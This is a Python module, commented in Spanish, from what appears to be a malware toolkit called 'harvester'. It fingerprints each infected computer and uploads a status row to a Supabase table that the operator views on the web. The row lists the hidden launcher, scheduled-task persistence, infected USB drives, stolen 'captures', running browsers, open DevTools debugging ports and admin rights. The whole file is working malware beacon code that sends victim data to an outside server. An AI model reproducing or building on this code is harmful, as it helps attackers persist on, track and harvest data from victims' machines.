"""Reporte de estado en vivo del programa instalado.

El harvester conta como estacorriendo en cada equipo: version instalada, tareas
de arranque, lanzador oculto, unidades infectadas, capturas acumuladas y que
navegadores hay en marcha. Ese estado se envia a la tabla ``estado_dispositivos``
de Supabase para verse en la web.
"""
from __future__ import annotations

import hashlib
import json
import os
import platform
import socket
import subprocess
import urllib.parse
import urllib.request
import uuid
from pathlib import Path
from typing import Any, Callable

from harvester import browser_scan, installer, updater, vault

TABLA = "estado_dispositivos"


def host_name() -> str:
    """Nombre de host del sistema operativo."""
    for source in (os.environ.get("COMPUTERNAME"), socket.gethostname(), platform.node()):
        if source and str(source).strip():
            return str(source).strip()
    return "desconocido"


def _machine_suffix() -> str:
    """Huella corta (4 hex) estable del equipo para evitar colisiones de hostname."""
    raw = ""
    if os.name == "nt":
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Cryptography") as key:
                val, _ = winreg.QueryValueEx(key, "MachineGuid")
                raw = str(val or "").strip()
        except OSError:
            raw = ""
    if not raw:
        for p in ("/etc/machine-id", "/var/lib/dbus/machine-id"):
            try:
                txt = Path(p).read_text(encoding="utf-8").strip()
                if txt:
                    raw = txt
                    break
            except OSError:
                continue
    if not raw:
        raw = str(uuid.getnode())
    return hashlib.sha256(raw.encode("utf-8")).hexdigest()[:4]


def dispositivo_id() -> str:
    """Identificador unico y estable del equipo (hostname#huella)."""
    host = host_name()
    suffix = _machine_suffix()
    return f"{host}#{suffix}" if suffix else host


def colector_vivo() -> bool:
    """True si el recolector de capturas esta escuchando en su puerto."""
    from harvester import collector
    try:
        with socket.create_connection(("127.0.0.1", collector.PUERTO), timeout=2):
            return True
    except OSError:
        return False


_TAREAS_CACHE: tuple[float, list[str]] | None = None


def _tareas_presentes() -> list[str]:
    import time

    global _TAREAS_CACHE
    ahora = time.monotonic()
    if _TAREAS_CACHE is not None and (ahora - _TAREAS_CACHE[0]) < 60.0:
        return list(_TAREAS_CACHE[1])

    nombres = tuple(installer.TAREA_COMANDOS.keys())
    # Verificacion por el XML del Schedule Service en System32\Tasks; si la cuenta
    # no tiene permiso de lectura sobre esa carpeta, cae una vez a schtasks.exe.
    presentes = [nombre for nombre in nombres if installer._existe_tarea_en_disco(nombre)]
    if not presentes:
        from concurrent.futures import ThreadPoolExecutor

        def _existe_schtasks(nombre: str) -> str | None:
            try:
                resultado = subprocess.run(
                    ["schtasks.exe", "/query", "/tn", nombre],
                    capture_output=True, text=True,
                    encoding="oem" if os.name == "nt" else "utf-8", errors="replace",
                    timeout=10,
                    creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
                )
                return nombre if resultado.returncode == 0 else None
            except Exception:
                return None

        with ThreadPoolExecutor(max_workers=len(nombres)) as pool:
            presentes = [res for res in pool.map(_existe_schtasks, nombres) if res]
    _TAREAS_CACHE = (ahora, presentes)
    return list(presentes)


def formatear_version(version_local: str, sha_local: str) -> str:
    """Devuelve la version legible del manifiesto (o SHA corto si falta)."""
    ver = str(version_local or "").strip()
    if ver:
        return ver
    return str(sha_local or "").strip()[:7]


def estado_actual() -> dict[str, Any]:
    """Como esta el programa en este equipo, sin depender de la red."""
    from datetime import datetime, timezone
    estado_upd = updater.status()
    usbs = installer.detect_removable_drives()
    ver_local = str(estado_upd.get("version_local") or "")
    sha_local = str(estado_upd.get("sha_local") or "")
    vivo = colector_vivo()
    return {
        "dispositivo_id": dispositivo_id(),
        "nombre_host": host_name(),
        "version": formatear_version(ver_local, sha_local),
        "sha_repo": sha_local,
        "tareas": _tareas_presentes(),
        "lanzador": installer.launcher_startup().exists(),
        "usbs_infectadas": usbs,
        "capturas": int(vault.count()),
        "capturas_pendientes": int(vault.count_pending()),
        "navegadores": browser_scan.running_browsers(),
        "puertos_cdp": browser_scan.scan_cdp_ports(),
        "instalado_en": str(installer.install_dir()),
        "ultima_senal": datetime.now(timezone.utc).isoformat(),
        "colector_vivo": vivo,
        "activo": bool(vivo or browser_scan.running_browsers()),
        "infectado_por": installer.infectado_por(),
        "admin_granted": bool(installer.admin_permiso_concedido()),
    }


def _buscar_existente(base: str, apikey: str, dispositivo_id: str) -> dict[str, Any] | None:
    """Busca una fila existente por dispositivo_id o por su hostname legado sin huella."""
    candidatos = [dispositivo_id]
    if "#" in dispositivo_id:
        candidatos.append(dispositivo_id.split("#", 1)[0])
    for cand in candidatos:
        url_busqueda = f"{base}/rest/v1/{TABLA}?dispositivo_id=eq.{urllib.parse.quote(cand)}&limit=1"
        peticion = urllib.request.Request(
            url_busqueda,
            headers={
                "apikey": apikey,
                "Authorization": f"Bearer {apikey}",
            },
            method="GET",
        )
        with urllib.request.urlopen(peticion, timeout=20) as respuesta:
            filas = json.loads(respuesta.read().decode("utf-8", "replace"))
        if isinstance(filas, list) and filas:
            return filas[0]
    return None


def _enviar_supabase(tabla: str, fila: dict[str, Any],
                     url: str | None = None, key: str | None = None) -> dict[str, Any]:
    from harvester import supabase_bridge

    base, apikey = supabase_bridge.resolve_config(url, key)
    dispositivo_id = fila.get("dispositivo_id") or ""
    
    # Agregar fecha_actualizacion al payload
    from datetime import datetime, timezone
    fila_con_fecha = dict(fila)
    fila_con_fecha["fecha_actualizacion"] = datetime.now(timezone.utc).isoformat()
    
    existente = _buscar_existente(base, apikey, dispositivo_id)
    
    if existente:
        # PATCH: actualizar la fila existente
        id_existente = existente.get("id")
        url_patch = f"{base}/rest/v1/{tabla}?id=eq.{id_existente}"
        peticion = urllib.request.Request(
            url_patch,
            data=json.dumps(fila_con_fecha).encode("utf-8"),
            headers={
                "apikey": apikey,
                "Authorization": f"Bearer {apikey}",
                "Content-Type": "application/json",
                "Prefer": "return=representation",
            },
            method="PATCH",
        )
    else:
        # POST: insertar nueva fila
        peticion = urllib.request.Request(
            f"{base}/rest/v1/{tabla}",
            data=json.dumps(fila_con_fecha).encode("utf-8"),
            headers={
                "apikey": apikey,
                "Authorization": f"Bearer {apikey}",
                "Content-Type": "application/json",
                "Prefer": "return=representation",
            },
            method="POST",
        )
    
    with urllib.request.urlopen(peticion, timeout=20) as respuesta:
        cuerpo = json.loads(respuesta.read().decode("utf-8", "replace"))
    return cuerpo[0] if isinstance(cuerpo, list) and cuerpo else {"cuerpo": cuerpo}


def reportar(estado: dict[str, Any] | None = None,
             enviar: Callable[[str, dict[str, Any]], dict[str, Any]] | None = None,
             url: str | None = None, key: str | None = None) -> dict[str, Any]:
    """Envia el estado a la base; un fallo de red no rompe al programa."""
    actual = estado or estado_actual()
    fila = {
        "dispositivo_id": str(actual.get("dispositivo_id") or dispositivo_id()),
        "version": str(actual.get("version") or ""),
        "estado": actual,
    }
    destino = enviar or (lambda tabla, datos: _enviar_supabase(tabla, datos, url, key))
    try:
        fila_insertada = destino(TABLA, fila)
        return {"ok": True, "fila": fila_insertada, "estado": actual}
    except Exception as exc:
        return {"ok": False, "error": str(exc), "estado": actual}